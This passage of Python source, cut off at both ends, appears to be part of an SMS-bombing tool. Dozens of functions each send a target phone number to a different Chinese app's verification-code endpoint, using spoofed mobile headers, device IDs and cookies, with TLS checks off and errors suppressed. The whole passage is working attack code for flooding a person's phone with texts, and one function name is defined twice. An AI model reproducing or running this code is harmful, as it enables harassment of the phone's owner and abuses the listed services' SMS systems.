        pass

def send_073(phone):
    v11 = 'http://47.108.160.216:8080/generateCode'
    v14 = {'phone': phone}
    try:
        requests.get(v11, params=v14, timeout=10, verify=False)
    except:
        pass

def send_074(phone):
    v11 = f'https://n.zy.16163.com/api/v1/phone-captchas/86-{phone}'
    try:
        requests.post(v11, timeout=10, verify=False)
    except:
        pass

def send_075(phone):
    v11 = 'https://wappass.baidu.com/wp/api/login/sms'
    v15 = {'staticpage': 'https%3A%2F%2Ficash.baidu.com%2Fstatic%2Fhiloan%2Fapp%2Fstatic%2Flogin%2Fv3Jump.html', 'charset': 'UTF-8', 'tpl': 'fbuym', 'apiver': 'v3', 'tt': '1523953619675', 'username': phone, 'dialogVerifyCode': '', 'vcodesign': '', 'vcodestr': '', 'countrycode': '', 'ctype': '', 'dv': 'tk0.44914422713025791523953610678%40gge0lq7k3YtmzBBH76D4aItHaIsGa1NGzXsOHVAk0lp6hi76JYtmzBBH76D4aItHaIsGa1NGzXsOHVAk0d769i76DYtmzBBH76D4aItHaIsGa1NGzXsOHVAk0~tkLi760YtmzBBH76D4aItHaIsGa1NGzXsOHVAk0PtxFi76KYtmzBBH76D4aItHaIsGa1NGzXsOHVAk0'}
    try:
        requests.post(v11, data=v15, timeout=10, verify=False)
    except:
        pass

def send_076(phone):
    v11 = 'https://formal.reset.whole.v2.solveapple.cn/api/client/member/sendMsg'
    v13 = {'companyCode': 'MM', 'phoneNum': phone}
    v12 = {'User-Agent': 'okhttp/4.11.0', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'companyCode': 'MM', 'appPkgName': 'com.find.search.baby.location', 'appCode': 'SJDWSSXR', 'oaId': 'F1B4E3F9825A4A4DB468EBF1CA0FD6C38d167affd63c32abfa58766cb5017157', 'Authorization': '', 'appVersion': '1.3', 'platform': 'android', 'Content-Type': 'application/json; charset=UTF-8'}
    try:
        requests.post(v11, json=v13, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_077(phone):
    v11 = 'https://api.chetuoche.net/api/user/sendYzmV2'
    v13 = {'user_type': 'customer', 'phone': phone, 'purpose': '2', 'smsType': '1'}
    v12 = {'User-Agent': 'okhttp-okgo/jeasonlzy', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'Accept-Language': 'zh-CN,zh;q=0.8', 'timestamp': '1782997720', 'sign': '0cee2a85a490572cc7cc34132a6ecd48', 'usertype': 'customer', 'appEntitySource': '101', 'orderPublishVersion': '2', 'Authorization': '', 'platform': 'android', 'version-name': '3.6.5', 'version-num': '351', 'platform-version-num': '16', 'phone-model': 'PJE110', 'environment': 'prd', 'channelSource': '101', 'appMarketSource': '4', 'appType': '1', 'device': '9ABE989F24753E5D7544640DD049103B36002C10', 'location': '39.90881,116.397411', 'Content-Type': 'application/json;charset=utf-8'}
    try:
        requests.post(v11, json=v13, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_078(phone):
    v11 = 'http://animaltranslate.91smhappy.com/security/smsCode'
    v14 = {'mobile': phone}
    v12 = {'User-Agent': 'okhttp/3.12.1', 'Connection': 'Keep-Alive', 'Accept': 'application/json', 'Accept-Encoding': 'gzip', 'content-type': 'application/json;charset=UTF-8', 'x-custom-p': 'com.zmw.maogou', 'x-custom-v': '2.6.0', 'x-custom-d': 'Android', 'x-custom-sv': '16', 'x-custom-c': 'oppo', 'x-custom-uid': '9609811a3f6cf3eb', 'token': '', 'x-custom-ua': 'Mozilla/5.0 (Linux; Android 16; PJE110 Build/TP1A.220905.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.179 Mobile Safari/537.36', 'Cookie': ''}
    try:
        requests.get(v11, params=v14, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_079(phone):
    v11 = 'https://apponline.365lawhelp.com/index.php/common/sendSms'
    v13 = {'phone': phone, 'type': 'checkregister'}
    v12 = {'User-Agent': 'okhttp/4.12.0', 'Accept-Encoding': 'gzip', 'version_number': '8.1.3', 'androidversion': '16', 'devicebrand': 'OnePlus:PJE110', 'edition': '8.1.3', 'system': 'android', 'source': 'oppo', 'sign': '05A98B7A50AB48B0C197555AF010334B', 'timestamp': '1782999068', 'Cookie': 'PHPSESSID=95bdc4103b97786ce9d617a5bf658fd2'}
    try:
        requests.post(v11, data=v13, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_080(phone):
    v11 = 'https://appapi.hooply.net/sms_code/send'
    v13 = {'phone': phone}
    v12 = {'User-Agent': 'okhttp/3.12.13', 'Accept-Encoding': 'gzip', 'version': 'android-2.7.5', 'areacode': '86', 'language': 'zh', 'signhl': '542B9BEA5C0BC8F67EEED19FFDB55812', 'appidhl': '1861318651400372224', 'noncehl': 'b2ebe447dce44690b924a47e87ec2bcc', 'timestamphl': '1783048592968', 'versionhl': '1.0.0', 'Cookie': 'XSESSIONID=N2QzZGRjMTUtMDc3Mi00YzNhLWE1NDctOGY1MDUyM2IxMzE3'}
    try:
        requests.post(v11, data=v13, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_081(phone):
    v11 = 'https://app.gxlns.cn/app_v1/message/sms/send/appLogin'
    v13 = {'phone': phone, 'oneClickErrType': '', 'oneClickErr': '', 'sourceType': 'login', 'equipmentId': '62f45488-f06c-42a7-8214-7a2d225682fb', 'deviceId': '62f45488-f06c-42a7-8214-7a2d225682fb', 'appVersion': '1.80.39', 'appType': 'android-app-user', 'osType': 'android', 'platform': 'android', 'deviceOs': 'android', 'mac': '0', 'oaid': 'F1B4E3F9825A4A4DB468EBF1CA0FD6C38d167affd63c32abfa58766cb5017157', 'idfa': '0', 'androidId': '0', 'systemVersion': '36', 'deviceModel': 'PJE110', 'deviceBrand': 'OnePlus', 'deviceOaid': 'F1B4E3F9825A4A4DB468EBF1CA0FD6C38d167affd63c32abfa58766cb5017157', 'deviceImei': '0', 'channel': 'android-oppo', 'marketName': 'android-oppo', 'runEnv': 'android'}
    v12 = {'User-Agent': 'okhttp/4.2.1', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'token': ''}
    try:
        requests.post(v11, data=v13, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_082(phone):
    v11 = 'https://api.yjq.com/main/app/anyms/account/v1/send-vfcode'
    v12 = {'user-agent': 'Dart/3.11 (dart:io)', 'phone-brand': 'vivo', 'accept-encoding': 'gzip', 'device-id': '', 'content-type': 'application/json', 'source_channel': 'APP', 'os-name': 'android', 'phone-os-version': 'DPD2221_A_14.1.7.31.W10.V000L1', 'sign': '1234', 'accept': 'application/json, text/javascript', 'accept-language': 'zh-cn', 'host': 'api.yjq.com', 'vcode': '1.4.8', 'phone-model': 'iPA2375'}
    v15 = {'phone': phone}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_083(phone):
    v11 = 'https://www.jiuchao.net:48080/app-api/member/auth/send-sms-code'
    v12 = {'Accept': '*/*', 'terminal': '32', 'tenant-id': '1', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/json;charset=UTF-8', 'Host': 'www.jiuchao.net:48080', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v15 = {'mobile': phone, 'scene': 1}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_084(phone):
    v11 = 'http://douwu.beifan888.cn/api/user/captcha'
    v12 = {'token': '', 'Content-Type': 'application/json; charset=UTF-8', 'Host': 'douwu.beifan888.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/4.9.0'}
    v15 = {'mobile': phone}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_085(phone):
    v11 = f'https://api.kuaiyazhineng.com/app/index/sendCode?telphone={phone}&select_yzmlogin=2&version=3.5.1&platform=android'
    v12 = {'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Host': 'api.kuaiyazhineng.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    try:
        requests.get(v11, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_086(phone):
    v11 = f'https://app.4s12580.com/znml/api/smsverify?sign=2C529487CFAA433DB60E47D596590F3E&model=3&sim={phone}'
    v12 = {'Authorization': 'mapgoo.net2015', 'AppKey': '83B96FA6FB77CDEC7C76BB535D4BA733', 'APP-VERSION': 'a-7.0.5', 'Query': '&&0&1783520408', 'Sign': '431c737e6e39775c1e995c5e923b0a87', 'language': 'zh-CN', 'Timezone': '2026-07-08 22:20:08+08:00;;Asia/Shanghai', 'userID': '0', 'model': 'iPA2375', 'brand': 'vivo', 'sysVersion': '14', 'token': '', 'Host': 'app.4s12580.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/4.12.0'}
    try:
        requests.get(v11, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_087(phone):
    v11 = 'https://iot-api.loncinindustries.com/api/login/login-monile-verify'
    v12 = {'Content-Language': 'zh_CN', 'Platform': 'ANDROID', 'Mansuoid': '', 'Blade-Auth': '', 'Version': '1.3.1', 'PhoneModel': 'vivo_iPA2375', 'Source': 'VOGE', 'Content-Type': 'application/json; charset=utf-8', 'Host': 'iot-api.loncinindustries.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/4.9.3'}
    try:
        requests.post(v11, data=phone, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_088(phone):
    v11 = 'https://admin.xiaohuangyachuxing.com/xhy-user-gateway/user/sendMsg'
    v12 = {'Content-Type': 'application/json; charset=UTF-8', 'Host': 'admin.xiaohuangyachuxing.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/3.12.6', 'trackId': '084ceb8c-752e-47a4-b7ef-75a6e70b1062', 'fromApp': 'app', 'sign': 'fe2099bfb2ef65f6d03a7c8898cf3dde471ef8be56656e74e460f1980783effa', 'regionId': '-1', 'lat': '', 'lng': '', 'sessionId': '', 'version': '222', 'timestamp': '1783521388', 'loginDevice': 'iPA2375'}
    v15 = {'messageType': '1', 'smsTypeEnum': 'SMS_TYPE_1', 'mobile': phone}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_089(phone):
    v11 = 'http://gateway.app.xsdwc.cjmxt.cn/api/phone/checkcode'
    v21 = {'uid': 0, 'loginKey': '', 'osType': 0, 'version': 500, 'channel': 'vivo', 'imei': 'e0d5c7afcca665d2', 'appCode': 'wanshengyeshequ', 'customerId': 88}
    v12 = {'headKey': json.dumps(v21, separators=(',', ':')), 'Content-Type': 'application/json;charset=UTF-8', 'Host': 'gateway.app.xsdwc.cjmxt.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/4.9.0'}
    v15 = {'number': phone, 'code': '86', 'checkCodeType': '1', 'imei': 'e0d5c7afcca665d2'}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_090(phone):
    v11 = f'http://api.ingeniouseyes.com/ineyes-api/api/common/sendVerifyCode?phone={phone}'
    v12 = {'Content-Type': 'application/json', 'token': '', 'device': 'Android_Cabinet', 'Accept-Language': 'zh_CN', 'Host': 'api.ingeniouseyes.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/3.14.9'}
    try:
        requests.get(v11, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_091(phone):
    v11 = 'https://ztypappapi.taichangwang.cn/v1/account/send-sms'
    v12 = {'X-Request-From': 'MobileApp', 'X-Request-Referer': 'wx3edd4ae2d7432758', 'NoEncryption': '1', 'osName': 'vivo', 'deviceBrand': 'vivo', 'User-Agent': 'uni-app-x/4.87', 'Content-Type': 'application/json; charset=utf-8', 'Host': 'ztypappapi.taichangwang.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v15 = {'type': 2, 'user_phone': phone}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_092(phone):
    v11 = 'https://www.magneton.com/whitebeardoctor/api/v1/authentication/retrieveSMSCode'
    v12 = {'Content-Type': 'application/json; charset=UTF-8', 'Host': 'www.magneton.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/4.12.0'}
    v15 = {'countryCode': '86', 'mobileNumber': phone, 'device': {'appName': 'WhiteBearDoctor', 'appVersion': '2.8', 'countryCode': 'CN', 'currencyCode': 'CNY', 'deviceId': '100d8559081756db47d', 'deviceName': 'Vivo iPA2375', 'languageCode': 'zh', 'latitude': '', 'locationEnabled': 0, 'longitude': '', 'machineModel': 'iPA2375', 'manufacturer': 'vivo', 'notificationEnabled': 0, 'platform': 1, 'systemName': 'Android', 'systemVersion': '14', 'timeZoneInterval': 28800}, 'landerId': ''}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_093(phone):
    v11 = 'https://engineer.fengxiu.cn/engineer/message/sendMessage'
    v12 = {'Content-Type': 'application/json;charset=utf-8', 'Host': 'engineer.fengxiu.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/3.9.1'}
    v15 = {'username': phone}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_094(phone):
    v11 = f'https://apirmbprod.rongmeibao.com/buyer_portal/buyer_user/get_verification_code?mobile={phone}'
    v12 = {'Authorization': '', 'end-side': 'APP', 'login-device-id': 'ac6b2a7d00b6091317b8a8b52b113807', 'Content-Type': 'application/json', 'x-teamy-trace-id': '73bfcd86353085bd5dbde2c1d697c163', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0', 'Host': 'apirmbprod.rongmeibao.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    try:
        requests.get(v11, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_095(phone):
    v11 = 'https://api.oqishang.com/v1/auth/sms'
    v12 = {'X-Auth-Token': '', 'X-Client': 'android/2.12.2', 'Accept': 'application/json, text/plain,,image/webp, */*', 'X-Mid': 'dW5rbm93bg==', 'X-Info': 'eyJhcHBfdmVyc2lvbiI6IjIuMTIuMiIsImRldmljZV9tb2RlbCI6ImlQQTIzNzUiLCJkZXZpY2Vfb3MiOiJBbmRyb2lkIiwicmVzb2x1dGlvbiI6IjI4MDAqMTk2OCIsImRldmljZV9tYW51ZmFjdHVyZXIiOiJ2aXZvIiwibWFjIjoidW5rbm93biIsImNhcnJpZXIiOiLmnKrnn6UiLCJpbWVpIjoidW5rbm93biIsImRldmljZV9vc192ZXJzaW9uIjoiMTQiLCJjdXN0b21lcl9pZCI6Ii0xIiwibmV0d29ya190eXBlIjoiV2lGaSIsImFuZHJvaWRfaWQiOiJ1bmtub3duIiwib2FpZCI6Ijk3NTkzYjg0NDM3MGNlN2FkZjM5ODUxMjNjODFiODljMTIyNjI5YTdlNDQzZmY3MDcwMDg2NmY2NjI3OTM5MWQifQ==', 'X-Platform': 'vivo', 'Accept-Encoding': 'identity', 'X-Device-Id': 'ef3f206f-5646-4a06-a5fe-e4f4cf57219f', 'Content-Type': 'application/json; charset=UTF-8', 'Host': 'api.oqishang.com', 'Connection': 'Keep-Alive', 'User-Agent': 'okhttp/4.9.0'}
    v15 = {'mobile': phone}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_101(phone):
    v11 = 'https://a.wdwlb.com/api/sms/send'
    v12 = {'Accept-Language': 'zh-CN,zh;q=0.8', 'User-Agent': 'Mozilla/5.0 (Linux; U; Android 14; zh-cn; iPA2375 Build/UP1A.231005.007) AppleWebKit/533.1 (KHTML, like Gecko) Version/5.0 Mobile Safari/533.1', 'x-wlb-timestamp': '1784093068061', 'x-wlb-sign': '13af7f65d7b7ead9c3fc4d18e8e4dee0', 'Content-Type': 'application/json;charset=utf-8', 'Host': 'a.wdwlb.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v15 = {'data': {'appType': 2, 'mobilePhone': phone, 'type': 2, 'voice': False}, 'platType': '1'}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_196(phone):
    v11 = 'https://lwspay.luowice.cn/lws/wechatlogin/mobileSend'
    v12 = {'user-agent': 'Dart/3.5 (dart:io)', 'content-type': 'application/json', 'accept-encoding': 'gzip', 'host': 'lwspay.luowice.cn'}
    v15 = {'event': 'register', 'mobile': phone}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_098(phone):
    v11 = f'https://api.qipeizhitongche.com/ps/api/other/code?phone={phone}'
    v12 = {'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Host': 'api.qipeizhitongche.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    try:
        requests.get(v11, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_099(phone):
    import time
    import random
    v11 = 'https://gateway.mymlsoft.com/gateway/user/api/newUserCenter/sendUserCenterCode'

    def v31(v28):
        return ''.join(random.choices('abcdef0123456789', k=v28))
    v14 = {'time': str(int(time.time() * 1000)), 'token': 'com.meiling.smartlife', 'sign': v31(32)}
    v12 = {'User-Agent': 'Dalvik/2.1.0 (Linux; U; Android 16; PJE110 Build/TP1A.220905.001)', 'machineCode': v31(16) + 'PJE110', 'Content-Type': 'application/json; charset=utf-8', 'Host': 'gateway.mymlsoft.com'}
    v15 = {'phone': phone}
    try:
        requests.post(v11, params=v14, json=v15, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_100(phone):
    import time
    import random
    v11 = 'https://interface.darenlaiye.com/darenlaiyeApp/user/addNewValidateCodeV202401'
    v22 = ''.join(random.choices('abcdef0123456789', k=20))
    v14 = {'phone': phone, 'rid': v22}
    v12 = {'User-Agent': 'Dart/3.12 (dart:io)', 'Accept-Encoding': 'gzip', 'content-type': 'application/json; charset=utf-8', 'content-length': '0', 'Host': 'interface.darenlaiye.com'}
    try:
        requests.post(v11, params=v14, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_101(phone):
    import time
    import random
    v11 = 'https://a.wdwlb.com/api/sms/send'
    v12 = {'User-Agent': 'Mozilla/5.0 (Linux; U; Android 16; zh-cn; PJE110 Build/TP1A.220905.001) AppleWebKit/533.1 (KHTML, like Gecko) Version/5.0 Mobile Safari/533.1', 'x-wlb-timestamp': str(int(time.time() * 1000)), 'x-wlb-sign': ''.join(random.choices('abcdef0123456789', k=31)), 'content-type': 'application/json;charset=utf-8', 'Host': 'a.wdwlb.com'}
    v15 = {'data': {'appType': 0, 'mobilePhone': phone, 'type': 2, 'voice': False}, 'platType': '1'}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_102(phone):
    v11 = 'https://api.hsfye.cn/api/login/send-sms-code'
    v12 = {'User-Agent': 'Mozilla/5.0 (Linux; Android 16; PJE110 Build/TP1A.220905.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.179 Mobile Safari/537.36 (Immersed/40.0) Html5Plus/1.0', 'Content-Type': 'application/json', 'YQ-App-Version-Code': '165', 'YQ-Platform': 'android', 'appid': 'wx51255f073', 'YQ-App-Id': 'wx51263', 'YQ-Token': '', 'platform': 'android', 'token': '', 'Host': 'api.hsfye.cn'}
    v15 = {'mobile': phone, 'type': 1}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_103(phone):
    import time
    import random
    v11 = 'https://app-api.fengchaojianzhi.com/user/auth/sms/send'

    def v32(v28):
        return ''.join(random.choices('ABCDEF0123456789', k=v28))

    def v31(v28):
        return ''.join(random.choices('abcdef0123456789', k=v28))

    def v33(v28):
        return ''.join(random.choices('abcdef0123456789-', k=v28))
    v12 = {'User-Agent': 'com.bljz.smj/1.4.4 (Android 36; PJE110_16.0.3.500(CN01); build:28) oem/OnePlus model/PJE110 screen/1080*2376/3.0', 'Accept': 'application/json', 'Content-Type': 'application/json', 'x-dev-brand': 'oneplus', 'x-os-version': '16', 'x-os-type': 'android', 'x-oaid': v32(32), 'x-dev-name': 'OnePlus PJE110', 'x-app-platform': '24', 'x-timezone': '+08:00', 'x-pkg-sc': 'oppo', 'x-android-id': v31(16), 'x-channel': 'oppo', 'x-device-id': v31(32), 'x-dev-network': 'wifi', 'x-trace-id': v33(36), 'x-app-version': '1.4.4', 'x-dev-model': 'PJE110', 'x-language': 'zh_CN', 'x-platform': 'app', 'Host': 'app-api.fengchaojianzhi.com'}
    v15 = {'phone': phone, 'type': 'login', 'channel': 'android'}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=10, verify=False)
    except:
        pass

def helper_05(phone):
    import time
    import random
    v23 = f"req_{''.join(random.choices('abcdef0123456789', k=12))}"
    v11 = f'https://apigateway.taipingtongren.com/appServer/user/login/sms?xRequestId={v23}'
    v12 = {'Host': 'apigateway.taipingtongren.com', 'x-request-id': v23, 'charset': 'utf-8', 'app_version': 'V2', 'accept-language': 'en', 'User-Agent': 'Mozilla/5.0 (Linux; Android 16; V2408A Build/BP2A.250605.031.A3_V0101L50; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.180 Mobile Safari/537.36 XWEB/1380353 MMWEBSDK/20240405 MMWEBID/1222 MicroMessenger/Lite Luggage/4.2.7 QQ/9.3.25.38950 NetType/WIFI Language/zh_CN ABI/arm64 MiniProgramEnv/android', 'source': 'weapp', 'token': '[object Null]', 'uid': '[object Null]', 'x-current-page': 'pages/login/phone', 'mp-app-id': 'wx6e00071282287075', 'partner_id': 'tptr', 'x-client-id': '751f305444267415', 'service': 'taiping-app', 'content-type': 'application/json', 'app_id': 'wx6e00071282287075', 'Referer': 'https://servicewechat.com/wx6e00071282287075/280/page-frame.html'}
    v15 = {'phone': phone}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_104(phone):
    v11 = 'https://pay.youtonwangluo.cn/app/noToken/getVerifiedCode'
    v12 = {'Host': 'pay.youtonwangluo.cn', 'charset': 'utf-8', 'User-Agent': '1', 'content-type': 'application/x-www-form-urlencoded', 'Referer': 'https://servicewechat.com/wx88cbdb89891347e3/27/page-frame.html'}
    v15 = {'phone': phone, 'type': '1'}
    try:
        requests.post(v11, data=v15, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_105(phone):
    v11 = 'https://union.dzafc.cn:8090/api/user/sendOTP'
    v12 = {'Accept-Encoding': 'gzip,compress,br,deflate', 'User-Agent': 'Mozilla/5.0 (Linux; Android 14; RMX3920 Build/UKQ1.231108.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.180 Mobile Safari/537.36 XWEB/1380353 MMWEBSDK/20240405 MMWEBID/8255 MicroMessenger/Lite Luggage/4.2.7 QQ/9.3.10.37675 NetType/WIFI Language/zh_CN ABI/arm64 MiniProgramEnv/android', 'authorization': '', 'content-type': 'application/json;charset=UTF-8', 'Referer': 'https://servicewechat.com/wxe9003199ad8f2b16/6/page-frame.html'}
    v15 = {'userId': phone}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_106(phone):
    v11 = 'https://api.cqjjb.cn/api/user/v2/common/sendCode'
    v12 = {'Accept-Encoding': 'gzip,compress,br,deflate', 'User-Agent': 'Mozilla/5.0 (Linux; Android 14; RMX3920 Build/UKQ1.231108.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.180 Mobile Safari/537.36 XWEB/1380353 MMWEBSDK/20240405 MMWEBID/8255 MicroMessenger/Lite Luggage/4.2.7 QQ/9.3.10.37675 NetType/4G Language/zh_CN ABI/arm64 MiniProgramEnv/android', 'content-type': 'application/json', 'token': '', 'Referer': 'https://servicewechat.com/wxf9f56c27e6f577db/27/page-frame.html'}
    v15 = {'mobile': phone}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_107(phone):
    v11 = 'https://gateway.smartzone.fjszws.cn:27002/auth/sendSms'
    v12 = {'Accept-Encoding': 'gzip,compress,br,deflate', 'User-Agent': 'Mozilla/5.0 (Linux; Android 14; RMX3920 Build/UKQ1.231108.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.180 Mobile Safari/537.36 XWEB/1380353 MMWEBSDK/20240405 MMWEBID/8255 MicroMessenger/Lite Luggage/4.2.7 QQ/9.3.10.37675 NetType/WIFI Language/zh_CN ABI/arm64 MiniProgramEnv/android', 'content-type': 'application/json;charset=UTF-8', 'Referer': 'https://servicewechat.com/wx63a08dfae51259c8/93/page-frame.html'}
    v15 = {'phone': phone, 'type': 4}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_108(phone):
    v11 = 'https://mallapp.henankejia.com/app-api/member/auth/send-sms-code'
    v12 = {'Accept-Encoding': 'gzip,compress,br,deflate', 'User-Agent': 'Mozilla/5.0 (Linux; Android 14; RMX3920 Build/UKQ1.231108.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.180 Mobile Safari/537.36 XWEB/1380353 MMWEBSDK/20240405 MMWEBID/8255 MicroMessenger/Lite Luggage/4.2.7 QQ/9.3.10.37675 NetType/4G Language/zh_CN ABI/arm64 MiniProgramEnv/android', 'content-type': 'application/json;charset=UTF-8', 'terminal': '10', 'platform': 'WechatMiniProgram', 'tenant-id': '1', 'accept': '*/*', 'Referer': 'https://servicewechat.com/wx3d1c105e19b69221/49/page-frame.html'}
    v15 = {'mobile': phone, 'scene': 1}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_109(phone):
    v11 = 'https://apikfscetc.scjtonline.cn/etc-pubapi/sms/send'
    v12 = {'Accept-Encoding': 'gzip,compress,br,deflate', 'User-Agent': 'Mozilla/5.0 (Linux; Android 14; RMX3920 Build/UKQ1.231108.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.180 Mobile Safari/537.36 XWEB/1380353 MMWEBSDK/20240405 MMWEBID/8255 MicroMessenger/Lite Luggage/4.2.7 QQ/9.3.10.37675 NetType/5G Language/zh_CN ABI/arm64 MiniProgramEnv/android', 'content-type': 'application/x-www-form-urlencoded', 'Referer': 'https://servicewechat.com/wx27a57fc3627c3717/184/page-frame.html'}
    v15 = {'signature': '123', 'phone': phone}
    try:
        requests.post(v11, data=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_110(phone):
    v11 = 'https://qtzl.etcjz.cn/newProd/prod/iaw/portal/sendCode'
    v12 = {'Accept-Encoding': 'gzip,compress,br,deflate', 'User-Agent': 'Mozilla/5.0 (Linux; Android 14; RMX3920 Build/UKQ1.231108.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.180 Mobile Safari/537.36 XWEB/1380353 MMWEBSDK/20240405 MMWEBID/8255 MicroMessenger/Lite Luggage/4.2.7 QQ/9.3.10.37675 NetType/5G Language/zh_CN ABI/arm64 MiniProgramEnv/android', 'content-type': 'application/json;charset=UTF-8', 'access-token': '', 'Referer': 'https://servicewechat.com/wx008c60533388527a/404/page-frame.html'}
    v15 = {'loginSource': '69af303ba2eb4608a099163f0d2a5dbd', 'accessToken': '', 'customerId': '', 'mobile': phone, 'businessType': 0}
    try:
        requests.post(v11, json=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_111(phone):
    v11 = 'https://www.jijindou.com/api/v1/accounts/register'
    v12 = {'Content-Type': 'application/x-www-form-urlencoded', 'Host': 'www.jijindou.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'Cookie': 'SERVERCORSID=b4711225ca906325899b7da6c21b3732|1784216255|1784216252; SERVERID=b4711225ca906325899b7da6c21b3732|1784216255|1784216252', 'X-Device-Identifier': 'GSM:IMEI=null', 'X-Device-Model': 'iPA2375', 'X-Device-Name': 'vivo', 'X-Device-Version': 'Android 14', 'X-App-Version': '7.3.2', 'X-Pkg-Store': 'vivo', 'X-Push-Alias': '6d00c44fca1a3d8ae99ed52c73aa0d89', 'X-Push-Rid': '170976fa8bac97b8f71', 'User-Agent': 'Fund/7.3.2(vivoiPA2375; Android 14 vivo)', 'X-Device-Info': 'null|Android|7.3.2|GSM:IMEI=null|vivo-iPA2375|14|MOBILE|325a3dd775ccd815|6d00c44fca1a3d8ae99ed52c73aa0d89|ae10817d-d2e3-38a8-bf3f-2287775ec58b|'}
    v15 = {'mobile_phone': phone, 'bound_device': 'true'}
    try:
        requests.post(v11, data=v15, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_112(phone):
